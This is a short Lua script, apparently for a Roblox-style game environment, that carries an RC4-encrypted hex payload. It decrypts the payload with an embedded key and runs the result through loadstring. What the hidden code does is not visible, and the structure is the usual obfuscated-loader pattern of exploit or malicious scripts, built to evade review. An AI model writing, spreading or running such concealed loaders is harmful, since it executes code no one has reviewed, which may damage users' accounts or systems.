--[[ ⚓ El Capitan on top ]]
local k="01dc2d6ed74cc2539aabf434bee713f267fcca63463492ce431fe935a90911b1"
local d="4117eed252b721a15a536f7b950219768c12a00abecd726ceb24b94bb1be12dcadd36faf39de329d11cca9e41ac742b4231054720bfdf7ce40352fabcc835729d6a09337c0d7568b513be233ae0e0e6b0c0dd44bbc321eca98e6047573359f14143d3a830a77040b49e531f1a9773fc3fc8469b98bbcf8ca63e3cbaa941875187274d2512a31f1903954ded6db4818aebc2ee69469e67b34497be6a6abbffad59e91b6bf1b28ac0adf7f648711d69bc5c72aa7a77881b4c914dd7c072ff4f3d6fca1b867f1a247f16c2abdb4b98f7f4e75c210bb11ca1b510719ffb049b1474e4881cada6664f9d482b5fc15714884747722b635c5421461fdf6d3b524803311e8158e004c287fa41b5280383c9acf28f42bb8d2992fd7f0166e473a8eb851bc1b41"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
